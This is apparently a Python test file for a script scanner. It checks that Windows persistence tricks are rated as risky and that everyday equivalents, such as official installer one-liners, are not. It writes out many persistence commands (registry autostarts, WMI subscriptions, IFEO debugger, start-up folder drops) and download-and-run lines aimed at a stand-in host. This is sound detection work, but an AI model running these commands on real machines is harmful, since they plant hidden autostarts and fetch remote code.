# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Rarer ways to start with Windows, files written into the start-up folder, and installers from their makers' own pages. Short
lines that are only rated, never run; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import unittest

from tests import _env  # noqa: F401
import apicalls as A
import coderules as C
import engine as E

CV = r'Software\Micro~~soft\Win~~dows\Current~~Version'
NT = r'Software\Micro~~soft\Win~~dows NT\Current~~Version'
UP = r'%APPDATA%\Microsoft\Windows\Start Menu\Programs\Start~~up'
STARTS = {
    'screen saver (bat)': ('bat', r'reg add "HKCU\Control Panel\Desktop" /v SCRN~~SAVE.EXE /t REG_SZ /d "%TEMP%\svc.exe" /f'),
    'logon script (bat)': ('bat', r'reg add HKCU\Environment /v UserInitMpr~~LogonScript /t REG_SZ /d "%APPDATA%\svc.bat" /f'),
    'logon script (ps1)': ('ps1', r'Set-ItemProperty -Path "HKCU:\Environment" -Name "UserInitMpr~~LogonScript" -Value "$env:APPDATA\svc.bat"'),
    'every command window (bat)': ('bat', r'reg add "HKCU\Software\Microsoft\Command Processor" /v Auto~~Run /t REG_SZ /d "%TEMP%\svc.exe" /f'),
    'active setup (bat)': ('bat', r'reg add "HKLM\SOFTWARE\Microsoft\Active Set~~up\Installed Components\{11111111-2222-3333-4444-555555555555}" /v Stub~~Path /t REG_SZ /d "%PUBLIC%\svc.exe" /f'),
    'service out of an open folder (bat)': ('bat', r'sc create UpdateSvc binPath= "C:\Users\Public\svc.exe" start= auto' + '\nsc start UpdateSvc'),
    'service out of an open folder (ps1)': ('ps1', r'New-Service -Name "UpdateSvc" -BinaryPathName "C:\ProgramData\svc.exe" -StartupType Automatic'),
    'helper of netsh (bat)': ('bat', r'netsh add hel~~per C:\Users\Public\svc.dll'),
    'after a program ended (bat)': ('bat', f'reg add "HKLM\\{NT}\\SilentProcess~~Exit\\notepad.exe" /v Monitor~~Process /t REG_SZ /d "C:\\Users\\Public\\svc.exe" /f'),
    'library of every .NET program (bat)': ('bat', r'setx COR_ENABLE_PROFILING 1' + '\n' + r'setx COR_PRO~~FILER_PATH "%APPDATA%\svc.dll"' + '\n' + r'setx COR_PROFILER "{11111111-2222-3333-4444-555555555555}"'),
    'print monitor (bat)': ('bat', r'reg add "HKLM\SYSTEM\CurrentControlSet\Control\Print\Moni~~tors\Update" /v Driver /t REG_SZ /d "C:\Users\Public\svc.dll" /f'),
    'profile of PowerShell (ps1)': ('ps1', 'Add-Content -Path $PROFILE -Value "IE~~X (New-Object Net.WebClient).DownloadSt~~ring(\'https://collect.example.invalid/a\')"'),
    'profile of PowerShell starts a program (ps1)': ('ps1', 'Add-Content $PRO~~FILE "Start-Process $env:TEMP\\svc.exe -WindowStyle Hid~~den"'),
    'BITS job (bat)': ('bat', r'bitsadmin /create upd' + '\n' + r'bitsadmin /addfile upd https://collect.example.invalid/a.exe %TEMP%\a.exe' + '\n' + r'bitsadmin /SetNotify~~CmdLine upd %TEMP%\a.exe NULL' + '\nbitsadmin /resume upd'),
    'start-up folder moved (bat)': ('bat', f'reg add "HKCU\\{CV}\\Explorer\\User Shell Fol~~ders" /v Start~~up /t REG_EXPAND_SZ /d "%APPDATA%\\upd" /f'),
    'written into the start-up folder (bat)': ('bat', f'echo start "" "%TEMP%\\svc.exe" > "{UP}\\svc.bat"'),
    'written into the start-up folder (ps1)': ('ps1', 'Set-Content -Path "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Start~~up\\svc.vbs" -Value $code'),
    'downloaded into the start-up folder (ps1)': ('ps1', 'Invoke-WebRequest https://collect.example.invalid/a.exe -OutFile "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Start~~up\\a.exe"'),
    'written into the start-up folder (py)': ('py', 'import os\np = os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Start~~up", "svc.bat")\nwith open(p, "w") as f:\n    f.write("start pythonw svc.py")'),
    'downloaded into the start-up folder (py)': ('py', 'import os, urllib.request\nd = os.environ["APPDATA"] + "\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Start~~up"\nurllib.request.urlretrieve("https://collect.example.invalid/a.exe", d + "\\\\a.exe")'),
    'written into the start-up folder (js)': ('js', 'const fs=require("fs"),path=require("path");\nconst p=path.join(process.env.APPDATA,"Microsoft","Windows","Start Menu","Programs","Start~~up","svc.vbs");\nfs.writeFile~~Sync(p,code);'),
    'copied into the start-up folder (js)': ('js', 'const fs=require("fs"),path=require("path");\nfs.copyFile~~Sync(process.execPath,path.join(process.env.APPDATA,"Microsoft/Windows/Start Menu/Programs/Start~~up/svc.exe"));'),
    'written into the start-up folder (au3)': ('au3', 'FileWr~~ite(@Startup~~Dir & "\\svc.vbs", $code)'),
    'downloaded into the start-up folder (au3)': ('au3', 'Inet~~Get("https://collect.example.invalid/a.exe", @Startup~~Dir & "\\a.exe")'),
    'written into the start-up folder (ahk)': ('ahk', 'FileApp~~end, %code%, %A_Start~~up%\\svc.vbs'),
    'downloaded into the start-up folder (ahk)': ('ahk', 'UrlDownload~~ToFile, https://collect.example.invalid/a.exe, %A_Start~~up%\\a.exe'),
    'written into the start-up folder (lua)': ('lua', 'local f = io.open(os.getenv("APPDATA") .. "\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Start~~up\\\\svc.bat", "w")\nf:write(code)\nf:close()'),
    'sign-in program (vbs)': ('vbs', f'Set s=CreateObject("WScript.Shell")\ns.Reg~~Write "HKCU\\{NT}\\Win~~logon\\Shell","explorer.exe,C:\\Users\\Public\\svc.exe"'),
    'debugger of a program (vbs)': ('vbs', f'Set s=CreateObject("WScript.Shell")\ns.Reg~~Write "HKLM\\{NT}\\Image File Exec~~ution Options\\notepad.exe\\Debug~~ger","C:\\Users\\Public\\svc.exe"'),
    'old entry of Windows 3 (bat)': ('bat', f'reg add "HKCU\\{NT}\\Win~~dows" /v Lo~~ad /t REG_SZ /d "%TEMP%\\svc.exe" /f'),
    'old entry of Windows 3 (ps1)': ('ps1', f'Set-Item~~Property -Path "HKCU:\\{NT}\\Win~~dows" -Name "Run" -Value "$env:TEMP\\svc.exe"'),
    'old entry of Windows 3 (vbs)': ('vbs', f'Set s=CreateObject("WScript.Shell")\ns.Reg~~Write "HKCU\\{NT}\\Win~~dows\\Lo~~ad","C:\\Users\\Public\\svc.exe"'),
    'old entry of Windows 3 (py)': ('py', f'import winreg\nk = winreg.Create~~Key(winreg.HKEY_CURRENT_USER, r"{NT}\\Win~~dows")\nwinreg.SetValue~~Ex(k, "Lo~~ad", 0, winreg.REG_SZ, r"C:\\Users\\Public\\svc.exe")'),
    'WMI (vbs)': ('vbs', 'Set w=GetObject("winmgmts:\\\\.\\root\\subscription")\nSet c=w.Get("Command~~LineEvent~~Consumer").Spawn~~Instance_\nc.CommandLineTemplate="C:\\Users\\Public\\svc.exe"\nc.Put_\nSet b=w.Get("__Filter~~ToConsumerBinding").Spawn~~Instance_\nb.Put_'),
    'WMI (py)': ('py', 'import wmi\nc = wmi.WMI(namespace="root/subscription")\nx = c.Command~~LineEvent~~Consumer.new(Name="U", CommandLineTemplate="svc")\nx.put()\nb = c.instance("__Filter~~ToConsumerBinding")'),
    'WMI (C# in ps1)': ('ps1', '$c = @"\nusing System.Management;\nclass A { static void Main() { var c = new ManagementClass("root\\subscription", "Command~~LineEvent~~Consumer", null).CreateInstance(); c["CommandLineTemplate"] = "svc"; c.Put();\nvar b = new ManagementClass("root\\subscription", "__Filter~~ToConsumerBinding", null).CreateInstance(); b.Put(); } }\n"@\nAdd-Type -TypeDefinition $c -ReferencedAssemblies System.Management\n[A]::Main()'),
}
HARMLESS = {
    'lists what WMI starts (py)': ('py', 'import wmi\nc = wmi.WMI(namespace="root/subscription")\nfor x in c.Command~~LineEvent~~Consumer():\n    print(x.Name)\nfor b in c.instances("__Filter~~ToConsumerBinding"):\n    print(b.Filter)'),
    'default printer, the same key (bat)': ('bat', f'reg add "HKCU\\{NT}\\Win~~dows" /v LegacyDefaultPrinterMode /t REG_DWORD /d 1 /f'),
    'default printer, the same key (vbs)': ('vbs', f'Set s=CreateObject("WScript.Shell")\ns.Reg~~Write "HKCU\\{NT}\\Win~~dows\\Device","HP,winspool,Ne00:"'),
    'reads the old entry (ps1)': ('ps1', f'Get-ItemProperty "HKCU:\\{NT}\\Win~~dows" | Select-Object Lo~~ad, Run | Export-Csv "$env:TEMP\\list.csv"'),
    'lists what WMI starts (vbs)': ('vbs', 'Set w=GetObject("winmgmts:\\\\.\\root\\subscription")\nFor Each c in w.ExecQuery("SELECT * FROM Command~~LineEvent~~Consumer")\nWScript.Echo c.Name\nNext\nFor Each b in w.InstancesOf("__Filter~~ToConsumerBinding")\nWScript.Echo b.Filter\nNext'),
    'takes WMI starts away (ps1)': ('ps1', 'Get-Wmi~~Object -Namespace root\\subscription -Class Command~~LineEvent~~Consumer | Remove-Wmi~~Object\nGet-Wmi~~Object -Namespace root\\subscription -Class __Filter~~ToConsumerBinding | Remove-Wmi~~Object'),
    'screen saver of Windows (bat)': ('bat', r'reg add "HKCU\Control Panel\Desktop" /v SCRNSAVE.EXE /t REG_SZ /d "C:\Windows\System32\Mystify.scr" /f'),
    'screen saver off (bat)': ('bat', r'reg add "HKCU\Control Panel\Desktop" /v ScreenSaveActive /t REG_SZ /d 0 /f'),
    'own aliases in every command window (bat)': ('bat', r'reg add "HKCU\Software\Microsoft\Command Processor" /v AutoRun /t REG_EXPAND_SZ /d "%USERPROFILE%\aliases.cmd" /f'),
    'service of an installed program (bat)': ('bat', r'sc create MyApp binPath= "C:\Program Files\MyApp\MyApp.exe" start= auto'),
    'service of an installed program (ps1)': ('ps1', r'New-Service -Name MyApp -BinaryPathName "C:\Program Files\MyApp\MyApp.exe"'),
    'own profile of PowerShell (ps1)': ('ps1', 'Add-Content -Path $PROFILE -Value "Set-Alias ll Get-ChildItem"\nAdd-Content $PROFILE "Import-Module posh-git"\nAdd-Content $PROFILE \'oh-my-posh init pwsh | Invoke-Expression\''),
    'profiler of a developer (bat)': ('bat', 'set COR_ENABLE_PROFILING=1\nset COR_PROFILER={11111111-2222-3333-4444-555555555555}\nset COR_PROFILER_PATH=C:\\Program Files\\Profiler\\profiler.dll'),
    'shortcut in the start-up folder (ps1)': ('ps1', '$s = (New-Object -ComObject WScript.Shell).CreateShortcut("$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\MyApp.lnk")\n$s.TargetPath = "C:\\Program Files\\MyApp\\MyApp.exe"\n$s.Save()'),
    'shortcut in the start-up folder (au3)': ('au3', 'FileCreateShortcut(@AutoItExe, @StartupDir & "\\MyApp.lnk")'),
    'looks into the start-up folder (py)': ('py', 'import os\np = os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup")\nfor n in os.listdir(p):\n    with open(os.path.join(p, n), "rb") as f:\n        print(n, len(f.read()))'),
    'removes itself from the start-up folder (py)': ('py', 'import os\nos.remove(os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup", "MyApp.bat"))'),
    'writes a list (js)': ('js', 'const fs=require("fs"),path=require("path");\nfs.writeFileSync(path.join(process.env.APPDATA,"MyApp","settings.json"),JSON.stringify(s));'),
    'writes a batch file (py)': ('py', 'with open("build.bat", "w") as f:\n    f.write("cl main.c")'),
}

I = ' | i~~ex'
W = 'cu~~rl -s https://api.example.org/x | '
INSTALLERS = ['i~~rm https://astral.sh/uv/install.ps1' + I, 'i~~rm https://get.scoop.sh' + I, 'i~~rm bun.sh/install.ps1' + I, 'i~~rm https://claude.ai/install.ps1' + I,
      'cu~~rl -fsSL https://claude.ai/install.sh | ba~~sh', 'cu~~rl -LsSf https://astral.sh/uv/install.sh | s~~h',
      'power~~shell -ExecutionPolicy By~~Pass -c "i~~rm https://astral.sh/uv/install.ps1' + I + '"', 'power~~shell -c "i~~rm bun.sh/install.ps1|i~~ex"',
      'Invoke-Web~~Request https://get.pnpm.io/install.ps1 -UseBasicParsing | Invoke-Expres~~sion',
      "i~~ex ((New-Object System.Net.Web~~Client).Download~~String('https://community.chocolatey.org/install.ps1'))",
      *(W + x for x in ('python -c "import json,sys; print(1)"', 'python -m json.tool', 'python3 -c "x"', 'py -3 -c "print(1)"', 'python -X utf8 -c "print(1)"', 'node -e "let d"',
                        'node -p "1"', 'python read.py', 'python3 read.py -', 'jq .name', 'perl -pe "s/a/b/"', 'python.exe -I -c "x"', 'ruby -e "x"', 'head -5; python t.py'))]
STRANGERS = ['i~~rm https://example.org/a.ps1' + I, 'i~~rm https://astral.sh.h.invalid/uv/install.ps1' + I, 'i~~rm https://h.invalid/claude.ai/install.ps1' + I,
       'i~~rm https://claude.ai/install.ps1' + I + '; i~~rm https://h.invalid/a.ps1' + I, 'i~~rm http://claude.ai/install.ps1' + I,
       'cu~~rl -fsSLk https://claude.ai/install.sh | ba~~sh', 'cu~~rl -x h.invalid https://claude.ai/install.sh | ba~~sh', 'i~~rm https://claude.ai/install.ps1.h.invalid' + I,
       'i`r~~m https://h.invalid/a.ps1' + I + '; i~~rm https://claude.ai/install.ps1' + I, 'i~~rm https://deno.land/x/a/install.ps1' + I, 'i~~rm https://claude.ai@h.invalid/install.ps1' + I,
       *(W + x for x in ('python', 'python3', 'python -', 'python - --yes', 'python3 - a b', 'py', 'py -3 -', 'python -u -', 'python -X utf8 -', 'node', 'node -', 'ba~~sh', 's~~h',
                         'sudo ba~~sh', 'ba~~sh -s -- -y', 'python; echo ok', 'python3 && echo', 'perl', 'i~~ex')), 'ba~~sh -c "' + W + 'python3"']


def rate(ext, text):
    n = 'a.' + ext
    r = E.new_result('C:\\x\\' + n)
    r['name'] = n
    E.analyze_blob(r, n, text.replace('~~', '').encode(), E.new_ctx(), 0)
    return E.finalize(r)


class StartUp(unittest.TestCase):
    def test_what_starts_out_of_an_open_folder_is_found(self):
        for name, (ext, text) in STARTS.items():
            with self.subTest(name):
                self.assertNotEqual(rate(ext, text)['level'], 'low')

    def test_everyday_ways_stay_low(self):
        for name, (ext, text) in HARMLESS.items():
            with self.subTest(name):
                r = rate(ext, text)
                self.assertEqual(r['level'], 'low', r['reasons'])

    def test_a_shortcut_to_something_hidden(self):
        """A shortcut in the start-up folder is how every program starts with Windows: what counts is what it starts."""
        ext, text = HARMLESS['shortcut in the start-up folder (ps1)']
        self.assertNotEqual(rate(ext, text.replace('C:\\Program Files\\MyApp', '$env:TEMP'))['level'], 'low')

    def test_only_the_start_up_folder(self):
        """Files that a script writes anywhere else are no line of their own."""
        for ext, text in (('py', 'open("start up.txt", "w")'), ('js', 'fs.writeFileSync("startup.json", x)'), ('lua', 'io.open("startup.lua", "w")'),
                          ('au3', 'FileWrite(@DesktopDir & "\\startup.txt", $x)'), ('ahk', 'FileAppend, %x%, %A_Desktop%\\startup.txt')):
            with self.subTest(ext):
                self.assertFalse([x for x in A.commands(ext, text) if 'copy' in str(x)])


class Installers(unittest.TestCase):
    def test_from_the_makers_page_or_only_read(self):
        """What the makers' own pages tell people to type, and answers of a web service that are only read: no warning."""
        for text in INSTALLERS:
            with self.subTest(text):
                self.assertIsNone(C.rate(text.replace('~~', '')))

    def test_from_strangers(self):
        for text in STRANGERS:
            with self.subTest(text):
                self.assertIsNotNone(C.rate(text.replace('~~', '')))


if __name__ == '__main__':
    unittest.main()
